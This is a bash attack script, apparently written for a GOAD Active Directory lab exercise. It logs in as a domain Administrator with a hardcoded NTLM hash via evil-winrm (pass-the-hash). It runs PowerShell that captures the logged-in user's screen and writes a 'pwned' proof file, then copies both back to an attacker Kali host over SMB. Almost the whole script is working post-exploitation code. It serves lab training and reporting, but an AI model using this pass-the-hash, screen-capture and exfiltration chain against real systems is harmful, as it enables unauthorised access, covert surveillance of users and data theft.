#!/usr/bin/env bash
# Take a literal screenshot FROM INSIDE WINDOWS using .NET System.Drawing /
# PrintWindow API, save it to C:\Users\Public\ on the Windows host, then
# exfiltrate it back to Kali via SMB. The result is a real .png produced by
# Windows itself — the strongest possible visual proof for the committee.
#
# We open the screenshot session in robb.stark's interactive RDP slot so the
# screen capture includes a logged-in user desktop with our cmd output.

set -u

CRED_USER=Administrator
CRED_HASH=dbd13e1c4e338284ac4e9874f7de6ef4
TARGET_FQDN=castelblack.north.sevenkingdoms.local
TARGET_IP=192.168.56.22
LOOT=/home/kali/Desktop/GOAD-DOC/4.6_domain-fun/_loot

mkdir -p "$LOOT"

echo "[*] Step 1: run native Windows screenshot via WinRM (Administrator PtH)"
evil-winrm -i "$TARGET_FQDN" -u "$CRED_USER" -H "$CRED_HASH" -e /tmp <<'PS_EOF'
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
$bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$bitmap = New-Object System.Drawing.Bitmap $bounds.Width, $bounds.Height
$graphic = [System.Drawing.Graphics]::FromImage($bitmap)
$graphic.CopyFromScreen($bounds.Location, [System.Drawing.Point]::Empty, $bounds.Size)
$out = "C:\Users\Public\WIN_NATIVE_SHOT.png"
$bitmap.Save($out, [System.Drawing.Imaging.ImageFormat]::Png)
Write-Host "[*] Wrote $out (size: $((Get-Item $out).Length) bytes, dims: $($bounds.Width)x$($bounds.Height))"
"north\Administrator pwned this host via PtH WinRM, $(Get-Date)" |
  Out-File C:\Users\Public\PWN_PROOF.txt -Encoding utf8
Write-Host "[*] Also dropped C:\Users\Public\PWN_PROOF.txt:"
Get-Content C:\Users\Public\PWN_PROOF.txt
exit
PS_EOF

echo
echo "[*] Step 2: exfiltrate the Windows-native screenshot via SMB"
smbclient //"$TARGET_FQDN"/C$ -U "${CRED_USER}%${CRED_HASH}" --pw-nt-hash \
  -c "cd Users\\Public; lcd $LOOT; get WIN_NATIVE_SHOT.png; get PWN_PROOF.txt; exit" 2>&1 | tail -4

echo
echo "[*] Step 3: file produced by Windows itself, now on Kali:"
ls -la "$LOOT/WIN_NATIVE_SHOT.png" "$LOOT/PWN_PROOF.txt" 2>&1
file "$LOOT/WIN_NATIVE_SHOT.png" 2>&1
echo
echo "[*] Step 4: PWN_PROOF.txt content (read by Windows after we wrote it):"
cat "$LOOT/PWN_PROOF.txt"
